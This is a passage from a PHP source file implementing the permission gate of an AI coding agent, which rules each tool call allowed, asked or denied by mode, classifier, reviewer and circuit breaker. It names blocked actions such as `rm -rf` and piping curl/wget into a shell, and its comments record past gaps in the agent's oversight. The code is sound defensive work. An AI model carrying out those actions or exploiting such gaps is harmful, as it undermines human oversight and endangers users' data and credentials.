<?php

declare(strict_types=1);

namespace SugarCraft\Code\Permissions;

use SugarCraft\Code\Config\Settings\UiSettings;
use SugarCraft\Code\ToolCall;
use SugarCraft\Code\Tools\BuiltIn\ApplyPatch;
use SugarCraft\Code\Tools\BuiltIn\SendMessageTool;
use SugarCraft\Code\Tools\Catalog\ToolCatalog;
use SugarCraft\Code\Tools\Edit\PatchParser;
use SugarCraft\Code\Tools\Catalog\ToolPermissionClass;
use SugarCraft\Code\Tools\McpToolBridge;
use SugarCraft\Plugins\Authorization\AccessPolicy;

/**
 * PermissionGate evaluates every ToolCall against the active PermissionMode
 * and returns a PermissionDecision (Allow / Deny / Ask).
 *
 * Rule matching is {@see PermissionRule}'s, and the whole grammar plus its
 * honest limits are documented on that class: `Bash(composer update *)`,
 * `Read(./.env)`, `mcp__git__*`. What is worth knowing HERE is that the
 * argument-scoped half of that language matched NOTHING until it moved there —
 * this class compared the tool name and only the tool name, so
 * `Deny Bash(rm -rf *)` and `Deny Read(./.env)` both evaluated to `allow` on a
 * measured run. Do not reintroduce a name comparison in this file; there is one
 * matcher and {@see PermissionRule::matches()} is it.
 *
 * Four modes are implemented here (P2B.S2 + P2B.S3):
 * - Default:     reads silently, and so does a `Bash` line made entirely of
 *                read-only commands ({@see ReadOnlyCommands}, setting
 *                `permissions.autoAllowReadOnly`); writes/networking
 *                (WebFetch included) Ask
 * - AcceptEdits: what Default allows, plus `Edit`/`Write` inside the project root, an `ApplyPatch`
 *                whose every path is, and the create-only
 *                shell primitives (`mkdir`/`touch`/`rmdir`) on contained
 *                paths auto-Allow; everything else — `rm`/`mv`/`cp`, WebFetch,
 *                protected and out-of-root paths — Ask (audit F-P4)
 * - Plan:        reads and provably read-only `Bash` Allow; `Write`/`Edit` of a
 *                Markdown plan directly under {@see PLANS_DIR} Allow (roadmap
 *                5.7-1); every other `Bash` and every other write Deny
 * - Auto:        everything runs gated by SafetyClassifier (Bash by command,
 *                Edit/Write by path, ApplyPatch by its worst path, WebFetch
 *                by what its URL carries), and
 *                `mcp__*` Asks unless its trusted server declared it
 *                read-only ({@see isReadOnlyMcpTool()}); a security finding
 *                ({@see SECURITY_CATEGORIES}) always Asks; any other flagged
 *                call goes to the optional {@see ExecReviewer} (roadmap
 *                5.11-2) and is otherwise Denied, and — ISS-013 — a shell
 *                command the classifier passed goes to that reviewer too
 *                when one is configured; 3-strike / 20-total
 *                circuit breaker
 *
 * The Plan line has been wrong twice, and both are worth knowing. It first
 * read "all writes Deny" while {@see evaluatePlan()} allowed every `Bash` call
 * a three-regex redirect check did not catch; it was then corrected to
 * "non-redirecting `Bash` Allow", which was accurate and was the defect —
 * `rm`, `sed -i`, `git push --force` and `echo x>f` all ran under the mode a
 * user picks to change nothing (audit F-P2). Plan now allows a `Bash` call only
 * when {@see isPlanReadOnlyBash()} proves every command in it read-only, and
 * denies everything else, unparseable lines included. A `Bash` DECLARATION,
 * which carries no command to judge, is still allowed: see {@see refuses()}.
 *
 * The `rm -rf /` / `rm -rf ~` circuit breaker (R3) is evaluated unconditionally in
 * `evaluate()`, before rules and before mode dispatch — no rule and no mode can
 * override it. The predicate itself is {@see RmRfFloor}.
 *
 * TWO ENTRY POINTS, and the difference between them is state:
 * - {@see evaluate()} settles a real {@see ToolCall} and, in Auto, RECORDS the
 *   outcome in this instance's circuit-breaker counters.
 * - {@see refuses()} answers a {@see ToolDeclaration} — a name a definition
 *   claims it will use — and touches nothing. Read that method before adding
 *   any other read-only caller.
 *
 * Both go through the one private {@see decide()}, so no mode's policy exists
 * in two places; the Auto arm is the only branch between them.
 *
 * A THIRD KIND OF CALLER wants neither: it wants to DISPLAY the policy, not
 * apply it. {@see mode()}, {@see modeSource()}, {@see rules()} and
 * {@see autoBreaker()} are the doors for that, and they exist so nobody
 * reaches for {@see evaluate()} to find out what this gate would do. Doing
 * that under Auto does not ask a question, it answers one and then changes
 * the subject — see {@see autoBreaker()}.
 *
 * @see PermissionMode for the full set of modes
 *
 * S-X06 (2026-11-13): this class's with*() methods hand-carry their constructor
 * inputs (fewer than seven, so exempt from the mutate() sweep); the ruling and
 * its guard live in tests/Support/MutateDriftGuardTest.php.
 */
final class PermissionGate
{
    /**
     * Filesystem primitive commands that AcceptEdits may auto-approve, via Bash,
     * when scoped to the working directory. Real tool calls route these through
     * Bash(command: "mkdir ..."); there is no dedicated "mkdir" tool at runtime.
     *
     * CREATE-ONLY, and `rm`, `mv` and `cp` used to be here (audit F-P4). The
     * mode named for accepting EDITS asked before every `Edit`/`Write` — the
     * reviewable, diff-previewed tools — while running `rm ./src/Main.php`
     * unprompted: the one destructive verb set was granted and the safe one
     * refused, which steered the model toward the opaque shell route
     * `Write.php`'s own doc-comment says that tool exists to avoid. Now the
     * tools carry the grant ({@see evaluateAcceptEdits()}) and the shell keeps
     * only the verbs that cannot destroy content: `mkdir`/`touch` create (a
     * `touch` of an existing file changes its times, not its bytes) and `rmdir`
     * removes only an EMPTY directory. `cp` and `mv` are not on the list
     * because both overwrite their destination; Claude Code's `acceptEdits`
     * makes the same cut.
     */
    private const SCOPED_WRITE_COMMANDS = ['mkdir', 'touch', 'rmdir'];

    /**
     * Circuit-breaker thresholds for Auto mode: the DEFAULTS of the
     * `permissions.autoStrikeLimit` / `permissions.autoTotalLimit` settings
     * (roadmap N-P4g), which {@see autoBreakerLimits()} resolves. Public so
     * the schema rows cite them rather than restate them.
     */
    public const STRIKE_THRESHOLD = 3;
    public const TOTAL_BLOCK_THRESHOLD = 20;

    /** The settings keys behind the two thresholds above. */
    public const STRIKE_LIMIT_SETTING = 'permissions.autoStrikeLimit';
    public const TOTAL_LIMIT_SETTING = 'permissions.autoTotalLimit';

    /**
     * The {@see SafetyClassifier} categories that are SECURITY FINDINGS
     * (roadmap 5.11-2): running code fetched from the network, sending data to
     * an endpoint the model chose, touching live credentials, granting cloud
     * or repository permissions, side-loading packages, opening interactive
     * shells or port forwards, and writing the repository's or the session's
     * own policy files. Under `auto` each of these ASKS the person — every
     * time: no reviewer verdict and no remembered "always" answer settles it,
     * only an explicit `permissionRules` entry, which is the user's own word.
     * Goose's rule, "a security finding forces an approval prompt even in
     * Auto mode", and the most restrictive verdict wins.
     *
     * They used to be Denied outright until a third strike turned them into a
     * question. A silent deny of `curl -X POST` to the user's own API told the
     * user nothing; since roadmap 1.C-2 an Ask is a real question in the TUI
     * (and on `-p` a terminal prompt, or a refusal without one), so the person
     * now decides on the first one.
     *
     * Every other category — production deploys and migrations, mass cloud
     * deletion, `git push --force` / `reset --hard`, `terraform destroy`,
     * cross-repo PRs, automation comments, session deletion, writes outside
     * the root — is operational rather than adversarial, and goes to the
     * {@see ExecReviewer} when one is configured (`autoReview`), else is
     * Denied with a strike as before.
     *
     * @var list<string>
     */
    public const SECURITY_CATEGORIES = [
        'curl/wget-into-shell',
        'external-endpoint',
        'live-credentials',
        'granting-iam-permissions',
        'granting-repo-permissions',
        'package-registry-sideload',
        'interactive-shell-portforward',
        SafetyClassifier::CATEGORY_PROTECTED_PATH_WRITE,
    ];

    /**
     * The breaker category an ISS-013 review of a pattern-list-passed shell
     * call is recorded under, and the basis line the reviewer itself is told.
     * The two differ on purpose: the first names a run of like verdicts to the
     * breaker, the second has to read honestly to a model being asked to judge
     * a call nothing flagged — telling it the classifier "flagged it as
     * unflagged" would invite exactly the hallucinated risk it must not invent.
     * Adds the pair for a non-shell call the `autoReviewScope`
     * widened in — same self-denial law, different words.
     */
    private const UNFLAGGED_REVIEW_CATEGORY = 'unflagged-shell';
    private const UNFLAGGED_REVIEW_BASIS = 'nothing — the pattern list passed this call, and auto mode reviews shell anyway';
    private const UNFLAGGED_REVIEW_CATEGORY_OTHER = 'unflagged-review';
    private const UNFLAGGED_REVIEW_BASIS_OTHER = 'nothing — the pattern list passed this call, and the autoReviewScope includes it';

    /**
     * The user-tier scope key naming which pattern-list-passed
     * calls auto mode reviews, its three accepted spellings, and the
     * read-write set `writes` adds to the shell-subject pair. `WebFetch`
     * rides as a literal because it has no NAME constant of its own, and
     * listing it here is the only place its reviewed-by-scope name lives.
     */
    public const AUTO_REVIEW_SCOPE_SETTING = 'autoReviewScope';
    public const AUTO_REVIEW_SCOPES = ['shell', 'writes', 'all'];
    public const AUTO_REVIEW_WRITE_TOOLS = ['Edit', 'Write', 'NotebookEdit', ApplyPatch::NAME, 'WebFetch'];

    // -------------------------------------------------------------------------
    // Auto-mode circuit breaker state
    // -------------------------------------------------------------------------
    private int $consecutiveBlocks = 0;
    private int $totalBlocks = 0;
    private ?string $lastBlockedCategory = null;

    /**
     * Why the latest {@see evaluate()} under `auto` asked or denied — the
     * classifier's category and, when one ran, the reviewer's verdict — or
     * null when it allowed or was not an `auto` classification. Read by
     * {@see \SugarCraft\Code\Hooks\BuiltIn\PermissionGateHook} so the
     * question or refusal the user sees says why.
     */
    private ?string $lastAutoReason = null;

    /**
     * Whether the latest {@see evaluate()} asked because of a security
     * finding, which a remembered session grant must not answer
     * ({@see SECURITY_CATEGORIES}).
     */
    private bool $forcedAsk = false;

    /**
     * Why the latest {@see evaluate()} was refused by the CHANNEL tool scope
     * (code-chat D6) — the operator's per-group / per-channel policy naming
     * what bound — or null. Read by
     * {@see \SugarCraft\Code\Hooks\BuiltIn\PermissionGateHook} so the refusal
     * says "Channel tool policy" and not "Permission mode". Like
     * {@see $lastAutoReason} it is written only on a real evaluate(), never
     * on the declaration-only {@see refuses()} path.
     */
    private ?string $lastChannelReason = null;

    /**
     * Where plan mode may write its plan (roadmap 5.7-1), relative to the
     * project root: a `.md` file directly in this directory is the one write
     * {@see evaluatePlan()} allows. Kilo and opencode carve out the same kind
     * of directory; without it a plan could only be written into the
     * transcript, where compaction can fold it away.
     */
    public const PLANS_DIR = '.candy-code/plans';

    /**
     * The mode this gate was switched away from by {@see withMode()}, so a
     * toggle that leaves `plan` returns to the mode it entered from rather
     * than to a guess. Null on a gate built by its constructor.
     */
    private ?PermissionMode $toggledFrom = null;

    /**
     * The mode this gate's line of switches STARTED in — the launch's
     * (`--permission-mode`, the env, the settings file) — carried by
     * {@see withMode()}. Null on the launch's own gate, which is its own.
     */
    private ?PermissionMode $launchMode = null;

    /**
     * The interactive session's "always allow" grants (roadmap 1.C-2) — see
     * {@see withSessionRules()}. Not a constructor parameter, and not
     * readonly: it is set only on a CLONE, so the gate a launch built is never
     * changed under anybody holding it.
     *
     * @var list<PermissionRule>
     */
    private array $sessionRules = [];

    /**
     * The tool grants the skills active in THIS turn carry (R-EXT-1,
     * C-EXT-2.b) — see {@see withTurnGrants()}. Not constructor parameters,
     * and not readonly: set only on a CLONE, exactly like the session rules
     * above, and carried by {@see withMode()} so a mid-turn mode toggle
     * cannot drop them.
     *
     * @var list<PermissionRule>
     */
    private array $turnAllowRules = [];

    /**
     * @var list<PermissionRule>
     */
    private array $turnDenyRules = [];

    /**
     * The channel tool scope this gate decides under (code-chat D6), pinned by
     * {@see withChannelScope()}; null means the session answers to no channel
     * policy. Not a constructor parameter and not readonly: set only on a
     * CLONE, exactly like the grants above, and carried by {@see withMode()}
     * so a mode toggle cannot drop the scope the admission resolved.
     */
    private ?ChannelToolScope $channelScope = null;

    /**
     * The tools of the one person this gate's work is done for, pinned by
     * {@see withAccess()}; null in a conversation everybody shares the rights
     * of. Set on a CLONE and carried like {@see $channelScope}.
     */
    private ?AccessScope $access = null;

    /**
     * The session's own gate, when the ceiling of {@see $access} is stricter
     * than the session's mode, so that {@see $mode} is the ceiling. It has a
     * say as well: what the session asks about or refuses by itself, it does
     * under any ceiling.
     */
    private ?self $beside = null;

    /**
     * This gate in `default`, when a person's work is judged in a mode that
     * would give them more or less than its rank says ({@see asksInstead()}).
     * Whoever may do more must never be refused, or asked about, what somebody
     * who may do less is not.
     */
    private ?self $asking = null;

    /** Why the latest {@see evaluate()} was refused by {@see $access}, or null; as {@see $lastChannelReason}. */
    private ?string $lastAccessReason = null;

    /**
     * The read-only auto-allow, pinned by {@see withReadOnlyAutoAllow()}; null
     * reads the setting on use ({@see readOnlyAutoAllow()}).
     */
    private ?bool $readOnlyAutoAllow = null;

    public function __construct(
        private readonly PermissionMode $mode,
        /** @var PermissionRule[] */
        private readonly array $rules = [],
        private readonly ?SafetyClassifier $classifier = null,
        /**
         * How to NAME the place `$mode` came from, for a surface that reports
         * the policy back to the user — `--permission-mode`,
         * `$CANDY_CODE_PERMISSION_MODE`, `permissionMode in /home/…/settings.json`.
         *
         * Carried ON THE GATE rather than looked up by the reporter, and that
         * is the whole point: {@see \SugarCraft\Code\Cli\Bootstrap::permissionGate()}
         * resolves this precedence chain ONCE per launch and the files behind
         * it are editable while the session runs, so a reporter that
         * re-derived the source could name a layer that is not the one this
         * gate was actually built from. Null means nobody recorded it — every
         * embedder, most tests, and {@see \SugarCraft\Code\Agents\AgentManager}'s
         * bare fallback — and a null is reported as "not recorded" rather than
         * guessed at.
         */
        private readonly ?string $modeSource = null,
        /**
         * The `auto` mode exec reviewer (roadmap 5.11-2), consulted for a
         * classified call that is not a security finding. Null — the
         * default, and what `autoReview: false` builds — keeps the
         * classifier's Deny and the circuit breaker as the whole policy.
         */
        private readonly ?ExecReviewer $reviewer = null,
    ) {}

    public function __clone()
    {
        // It counts strikes of its own, which a copy may not share.
        $this->beside = $this->beside === null ? null : clone $this->beside;
        $this->asking = $this->asking === null ? null : clone $this->asking;
    }

    /** The `auto` exec reviewer this gate consults, or null. */
    public function reviewer(): ?ExecReviewer
    {
        return $this->reviewer;
    }

    /**
     * Why the latest {@see evaluate()} under `auto` asked or denied, or null
     * — see {@see $lastAutoReason}.
     */
    public function lastAutoReason(): ?string
    {
        return $this->lastAutoReason;
    }

    /**
     * Why the latest {@see evaluate()} was refused by a channel tool scope
     * (code-chat D6), or null — see {@see $lastChannelReason}. The hook reads
     * this to word the refusal as the operator's channel policy speaking,
     * rather than as the permission mode.
     */
    public function lastChannelReason(): ?string
    {
        return $this->lastChannelReason;
    }

    /** Why the latest {@see evaluate()} was refused by what one person may use ({@see withAccess()}), or null. */
    public function lastAccessReason(): ?string
    {
        return $this->lastAccessReason;
    }

    /**
     * Whether the latest {@see evaluate()} asked because of a security
     * finding — a question no remembered "always" may answer
     * ({@see $forcedAsk}), so the modal must not offer to remember it.
     */
    public function lastAskForced(): bool
    {
        return $this->forcedAsk;
    }

    /**
     * Returns the permission mode this gate was configured with.
     */
    public function mode(): PermissionMode
    {
        return $this->mode;
    }

    /**
     * The mode the session itself is in, which is not {@see mode()} when that
     * is the ceiling of the person the work is for. For telling and switching
     * it; no call is judged by it alone.
     */
    public function sessionMode(): PermissionMode
    {
        return $this->own()->mode;
    }

    /** This gate without the ceiling of {@see $access}. Not for judging anything: the person's tools may not be on it. */
    private function own(): self
    {
        return $this->beside ?? $this;
    }

    /**
     * How the caller that built this gate named the source of {@see mode()},
     * or null when it did not say. See the constructor parameter.
     */
    public function modeSource(): ?string
    {
        return $this->modeSource;
    }

    /**
     * This gate's rules, classifier and session grants under `$mode` — the
     * runtime mode switch (roadmap 5.7-1, `Alt+M`).
     *
     * A NEW GATE, never a mutation: the turn already forked keeps the gate
     * it started with, and every holder of this one keeps its mode. The
     * Auto circuit breaker starts fresh, because its counters measure blocks
     * under the mode they were recorded in. `$source` names the switch for
     * `/permissions` ({@see modeSource()}); {@see toggledFrom()} remembers
     * this gate's mode so a toggle can return to it.
     */
    public function withMode(PermissionMode $mode, ?string $source = null): self
    {
        $gate = new self($mode, $this->rules, $this->classifier, $source ?? $this->modeSource, $this->reviewer);
        $gate->sessionRules = $this->sessionRules;
        $gate->turnAllowRules = $this->turnAllowRules;
        $gate->turnDenyRules = $this->turnDenyRules;
        $gate->toggledFrom = $this->sessionMode();
        $gate->launchMode = $this->launchMode();

        return $gate->withLimitsOf($this);
    }

    /**
     * This gate's rules, classifier and reviewer in a process of their own
     * under $mode: no session answer, no turn grant and no mode to go back to
     * comes with them. A chat channel's limits do: they are not the session's
     * to leave behind.
     */
    public function relaunchedIn(PermissionMode $mode, ?string $source = null): self
    {
        return (new self($mode, $this->rules, $this->classifier, $source ?? $this->modeSource, $this->reviewer))->withLimitsOf($this);
    }

    /**
     * The mode the session was LAUNCHED in, however often it was switched
     * since. `/permissions mode` may switch back to `bypass-permissions` or
     * `dont-ask` only when the launch chose it: an in-session switch that
     * stops every question is a decision for the command line, not for a
     * transcript the model is writing into.
     */
    public function launchMode(): PermissionMode
    {
        return $this->launchMode ?? $this->mode;
    }

    /**
     * The mode {@see withMode()} switched away from to make this gate, or
     * null when it was built directly.
     */
    public function toggledFrom(): ?PermissionMode
    {
        return $this->toggledFrom;
    }

    /**
     * The rules this gate decides by, in the order {@see evaluateRules()}
     * tries them — FIRST MATCH WINS, so the order is part of the policy and
     * not an incidental array order.
     *
     * Exists so that a caller which wants to SHOW the policy does not have to
     * probe for it. Without this the only way to learn what a gate refuses was
     * to hand it tool calls and watch, and under {@see PermissionMode::Auto}
     * that is not a question — it is a state change: {@see evaluate()} records
     * every outcome in the circuit-breaker counters, so a read-only screen
     * built on it would reset the strike run it was drawing. Read-only
     * inspection needs a read-only door, and this is it.
     *
     * @return list<PermissionRule>
     */
    public function rules(): array
    {
        return array_values($this->rules);
    }

    /**
     * This gate, plus the `Allow` rules an interactive session's "always"
     * answers produced ({@see SessionPermissionMemo}, roadmap 1.C-2).
     *
     * THEY ONLY EVER ANSWER A QUESTION. A session rule is consulted after
     * everything else has decided, and only when the decision is `Ask`: it
     * turns that question into the `Allow` the user already gave, and it can
     * never touch a `Deny` — a configured deny rule, Plan mode's refusals,
     * `dont-ask`, Auto's classifier blocks and the `rm -rf /` breaker all win
     * exactly as they did. That is narrower than Appendix O §5.1's "prepended
     * `permissionRules` entry", on purpose: prepended, a remembered
     * `Allow Bash(git *)` would outrank a configured `Deny Bash(git push *)`,
     * and "don't ask me again" is not "ignore my policy".
     *
     * A CLONE, so the circuit-breaker state at the moment of the call carries
     * over and the receiver is left untouched. Rules that are not `Allow` are
     * refused: a remembered answer cannot take capability away, and the gate's
     * configured rules are where a refusal is spelled.
     *
     * @param list<PermissionRule> $rules
     *
     * @throws \InvalidArgumentException when a rule is not an `Allow`
     */
    public function withSessionRules(array $rules): self
    {
        foreach ($rules as $rule) {
            if (!$rule instanceof PermissionRule || $rule->action !== PermissionAction::Allow) {
                throw new \InvalidArgumentException('A session permission rule can only allow.');
            }
        }

        $copy = clone $this;
        $copy->sessionRules = array_values($rules);
        $copy->beside = $copy->beside?->withSessionRules($rules);
        $copy->asking = $copy->asking?->withSessionRules($rules);

        return $copy;
    }

    /**
     * The session's remembered grants, read-only — see {@see withSessionRules()}.
     *
     * @return list<PermissionRule>
     */
    public function sessionRules(): array
    {
        return $this->sessionRules;
    }

    /**
     * This gate, deciding under the given channel tool scope (code-chat D6) —
     * the policy an operator wrote for the channel, group, or sender a session
     * answers to, RESOLVED AT ADMISSION by
     * {@see \SugarCraft\Code\Channels\ChannelToolPolicyService} and attached
     * where the per-dispatch gate is chosen.
     *
     * A RESTRICTION, never a grant: {@see ChannelToolScope} can refuse a tool
     * before rules and modes speak, and can stand a call down into the normal
     * chain, but it can never ALLOW anything the chain would not. Null — the
     * shape every local session carries — returns this same gate untouched, so
     * an unscoped session's decisions stay byte-identical, object for object.
     *
     * A CLONE otherwise, like {@see withSessionRules()}: the launch's gate is
     * never changed under anybody holding it.
     */
    public function withChannelScope(?ChannelToolScope $scope): self
    {
        if ($scope === null) {
            return $this;
        }

        $copy = clone $this;
        $copy->channelScope = $scope;
        $copy->beside = $copy->beside?->withChannelScope($scope);
        $copy->asking = $copy->asking?->withChannelScope($scope);

        return $copy;
    }

    /**
     * The channel tool scope this gate decides under, or null — read-only,
     * for the surfaces that SHOW policy.
     */
    public function channelScope(): ?ChannelToolScope
    {
        return $this->channelScope;
    }

    /**
     * This gate for the work of one person: only the tools their policy lists,
     * in no more permissive a mode than its ceiling. Rules and questions stay
     * as they are, so the policy only ever takes something away.
     */
    public function withAccessPolicy(AccessPolicy $policy): self
    {
        return $this->withAccess(AccessScope::of($policy));
    }

    /**
     * {@see withAccessPolicy()} with a scope somebody has already; null, which
     * every conversation has that nobody was authorized in, returns this gate
     * itself. A scope replaces the one before: a turn runs for one person.
     */
    public function withAccess(?AccessScope $access): self
    {
        if ($access === null) {
            return $this;
        }

        $own = $this->unlimited();
        $gate = $own;
        if ($access->ceiling()->isStricterThan($own->mode)) {
            $gate = $own->inMode($access->ceiling());
            $gate->beside = $own;
        }
        $gate->access = $access;
        if ($gate->mode === PermissionMode::Plan || ($gate->mode === PermissionMode::Auto && $gate->beside !== null)) {
            $gate->asking = $own->inMode(PermissionMode::Default);
            $gate->asking->access = $access;
        }

        return $gate;
    }

    /** This gate, which nobody's access limits, in $mode. */
    private function inMode(PermissionMode $mode): self
    {
        $gate = new self($mode, $this->rules, $this->classifier, $this->modeSource, $this->reviewer);
        $gate->sessionRules = $this->sessionRules;
        $gate->turnAllowRules = $this->turnAllowRules;
        $gate->turnDenyRules = $this->turnDenyRules;
        $gate->readOnlyAutoAllow = $this->readOnlyAutoAllow;
        $gate->channelScope = $this->channelScope;
        $gate->toggledFrom = $this->toggledFrom;
        $gate->launchMode = $this->launchMode();

        return $gate;
    }

    /**
     * Whether {@see $asking} answers a call this gate's mode answered with
     * $decision. `plan` lets a plan be written that every mode below it asks
     * about; as somebody's ceiling it also lets through read-only commands that
     * they may ask about. `auto` refuses what they ask about, and asks again
     * about what was answered for good there.
     */
    private function asksInstead(?PermissionDecision $decision, string $tool): bool
    {
        return $this->asking !== null && match ($decision) {
            PermissionDecision::Allow => $this->mode === PermissionMode::Plan && ($this->beside !== null || self::writesPlans($tool)),
            PermissionDecision::Ask, PermissionDecision::Deny => $this->mode === PermissionMode::Auto,
            null => false,
        };
    }

    /** Whether $tool can do the one write of plan mode ({@see evaluatePlan()}). */
    private static function writesPlans(string $tool): bool
    {
        return $tool === ApplyPatch::NAME || \in_array($tool, self::EDIT_TOOLS, true);
    }

    /** A copy of the session's own gate as it is with nobody named. */
    private function unlimited(): self
    {
        $own = clone $this->own();
        $own->access = null;
        $own->beside = null;
        $own->asking = null;

        return $own;
    }

    /**
     * Whether the model is told of $tool. What the person can never use is left
     * out where they speak alone; in plan mode, so is what the mode refuses by
     * declaration, but for $inPlanMode, which stand for something it allows.
     *
     * @param list<string> $inPlanMode
     */
    public function offers(string $tool, array $inPlanMode): bool
    {
        $gate = $this->forTheList();
        if ($gate->access?->refusesEveryCallTo($tool) === true) {
            return false;
        }

        return $gate->mode() !== PermissionMode::Plan
            || \in_array($tool, $inPlanMode, true)
            || !$gate->refuses(new ToolDeclaration($tool));
    }

    /**
     * The gate the list of tools is made by, which no call is ever judged by. Where several people speak it is
     * the conversation's own, whoever speaks now, so that the list stays what
     * the model has read already; the calls are judged by this gate all the same.
     */
    private function forTheList(): self
    {
        return $this->access === null || $this->access->isAlone() ? $this : $this->unlimited();
    }

    /** Whose tools this gate judges by, or null when it does not look at the person. */
    public function access(): ?AccessScope
    {
        return $this->access;
    }

    /**
     * Whether something other than rules and mode limits this gate: a chat
     * channel's tools, or one person's. Such limits live in this process only,
     * so work that leaves it has to be refused, and a gate built beside this
     * one takes them over with {@see withLimitsOf()}.
     */
    public function isLimited(): bool
    {
        return $this->channelScope !== null || $this->access !== null;
    }

    /**
     * This gate under the limits of $other ({@see isLimited()}). The one way
     * they pass from a gate to another, so that neither is forgotten: every
     * place that builds a gate for work of a session it does not own ends in
     * this call.
     */
    public function withLimitsOf(?self $other): self
    {
        return $other === null ? $this : $this->withChannelScope($other->channelScope)->withAccess($other->access);
    }

    /**
     * Why the limits of this gate alone refuse $call, or null. For something
     * done on the way to a call that was judged already, such as the address a
     * page fetch is sent on to.
     */
    public function limitRefusal(ToolCall $call, ?string $projectRoot = null): ?string
    {
        return $this->channelScope?->verdictForCall($call) ?? $this->access?->refusal($call, $projectRoot);
    }

    /**
     * This gate, plus the tool grants the skills ACTIVE IN THIS TURN carry
     * ({@see \SugarCraft\Code\Skills\ActiveSkillEffects}, R-EXT-1).
     *
     * THE TWO LISTS DO DIFFERENT JOBS, and each obeys the strictest rule the
     * gate already has for its kind:
     *  - `$deny` refuses BEFORE the mode speaks, like a configured `Deny`
     *    rule and the step-0 breaker: a skill that disallows `Bash` this turn
     *    means it even in `acceptEdits`, `bypassPermissions` or `dontAsk` —
     *    the ask it removes is the ask the skill asked for away. It cannot,
     *    however, outrank the configured rules that already answered (a
     *    configured Deny was decided by the operator, not the skill).
     *  - `$allow` answers an `Ask` and nothing else, on the session-rule
     *    model: consulted after everything else has decided, never touching
     *    a `Deny`, never answering a FORCED ask (a security finding's or a
     *    keystroke-typing question is put every time — a skill body is not
     *    the user saying "don't ask me again"). Unlike a session grant it
     *    matches each rule AS WRITTEN per call: the memo's argument rewrite
     *    and chain-segment coverage answer a question the USER already
     *    answered; a skill's pre-approval stretches to no more than the
     *    pattern its author typed.
     *
     * A CLONE, like {@see withSessionRules()}. The lists live exactly one
     * turn: the step loop re-derives from the messages at every step and
     * carries `[]` the moment no skill is active, so a grant cannot outlive
     * the prompt that earned it.
     *
     * @param list<PermissionRule> $allow
     * @param list<PermissionRule> $deny
     *
     * @throws \InvalidArgumentException when an `$allow` entry is not an
     *         `Allow` or a `$deny` entry is not a `Deny` — a grant that
     *         takes capability away is not a grant, and a refusal smuggled
     *         into the allow list would never be honoured as one either
     */
    public function withTurnGrants(array $allow, array $deny): self
    {
        foreach ($allow as $rule) {
            if (!$rule instanceof PermissionRule || $rule->action !== PermissionAction::Allow) {
                throw new \InvalidArgumentException('A turn permission grant can only allow.');
            }
        }
        foreach ($deny as $rule) {
            if (!$rule instanceof PermissionRule || $rule->action !== PermissionAction::Deny) {
                throw new \InvalidArgumentException('A turn permission refusal can only deny.');
            }
        }

        $copy = clone $this;
        $copy->turnAllowRules = array_values($allow);
        $copy->turnDenyRules = array_values($deny);
        $copy->beside = $copy->beside?->withTurnGrants($allow, $deny);
        $copy->asking = $copy->asking?->withTurnGrants($allow, $deny);

        return $copy;
    }

    /**
     * The active turn's grants, read-only — see {@see withTurnGrants()}.
     *
     * @return list<PermissionRule>
     */
    public function turnAllowRules(): array
    {
        return $this->turnAllowRules;
    }

    /**
     * @return list<PermissionRule>
     */
    public function turnDenyRules(): array
    {
        return $this->turnDenyRules;
    }

    /**
     * Whether this gate carries any turn grants at all — the cheap test the
     * step loop uses to decide whether a clear needs a swap.
     */
    public function hasTurnGrants(): bool
    {
        return $this->turnAllowRules !== [] || $this->turnDenyRules !== [];
    }

    /**
     * A snapshot of the {@see PermissionMode::Auto} circuit breaker: where the
     * strike run stands, and the thresholds it is measured against.
     *
     * READ-ONLY, for the same reason {@see rules()} is. {@see evaluate()} is
     * the only thing that moves these numbers and it must stay that way — a
     * `/permissions` screen that advanced the counters it was displaying would
     * be a safety state changed by looking at it.
     *
     * THE THRESHOLDS RIDE ALONG deliberately. They are the values
     * {@see evaluateAuto()} compares against ({@see autoBreakerLimits()}), so
     * a display that printed its own "of 3" would be a second copy of the
     * policy, free to disagree with the enforced one the day a setting moves.
     * Handing back what the evaluator resolves makes that disagreement
     * impossible rather than merely unlikely.
     *
     * @return array{consecutiveBlocks: int, totalBlocks: int, lastBlockedCategory: ?string, strikeThreshold: int, totalBlockThreshold: int}
     */
    public function autoBreaker(): array
    {
        $limits = self::autoBreakerLimits();
        $own = $this->own();

        return [
            'consecutiveBlocks' => $own->consecutiveBlocks,
            'totalBlocks' => $own->totalBlocks,
            'lastBlockedCategory' => $own->lastBlockedCategory,
            'strikeThreshold' => $limits['strike'],
            'totalBlockThreshold' => $limits['total'],
        ];
    }

    /**
     * The two Auto breaker thresholds as this process reads them: the
     * `permissions.autoStrikeLimit` / `permissions.autoTotalLimit` settings
     * (roadmap N-P4g), else {@see STRIKE_THRESHOLD} / {@see TOTAL_BLOCK_THRESHOLD}.
     *
     * READ ON USE, not captured at construction: the gate is built at launch
     * (and again by every `withMode()` toggle, `AgentManager` and the session
     * host), so a value frozen into the instance would make the key apply at
     * restart only and differ between those builders. The read goes through
     * {@see UiSettings}, which holds the merged settings until a save in the
     * settings view drops them, so a turn started after the save — the
     * forked child evaluates the calls — compares against the new numbers.
     * USER TIER ONLY (Security): a repository raising them would let a run of
     * blocked calls go on longer before anyone is asked. A value outside its
     * range reads as the default, never as "no breaker".
     *
     * @return array{strike: int, total: int}
     */
    public static function autoBreakerLimits(): array
    {
        return [
            'strike' => UiSettings::int(self::STRIKE_LIMIT_SETTING),
            'total' => UiSettings::int(self::TOTAL_LIMIT_SETTING),
        ];
    }

    /**
     * Evaluate a REAL tool call and return the permission decision for the
     * current mode.
     *
     * MUTATES in {@see PermissionMode::Auto}: the decision advances (or resets)
     * this instance's circuit-breaker counters, which is how a third
     * consecutive block of one category escalates to `Ask`. Never call this to
     * ask a hypothetical question — a call that did not really happen must not
     * move a counter a real one is judged by. {@see refuses()} is the read-only
     * question, and it takes a type this method will not accept so the two
     * cannot be mixed up at a call site.
     *
     * @param string|null $projectRoot The workspace root the call's tool
     *        resolves a relative path against. Supplied, a path-scoped rule is
     *        also matched against the call as the tool will read it — anchored
     *        at the root and resolved through symlinks — so
     *        `Deny Read(/proj/secret.txt)` stops `secret.txt` and a symlink to
     *        it (audit F-J3; {@see PermissionRule::matches()}). The live hook
     *        chain ({@see \SugarCraft\Code\Hooks\BuiltIn\PermissionGateHook})
     *        and the sub-agent gate ({@see \SugarCraft\Code\Agents\AgentManager})
     *        pass one. Null keeps the lexical-only matching, which judges a
     *        path by its spelling alone — what a caller without a root (Chat's
     *        own `!` shell checks, a bare embedder) gets.
     * @param string|null $sessionId The session the call belongs to, so an
     *        `auto` {@see ExecReviewer} can read what the user asked for. Null
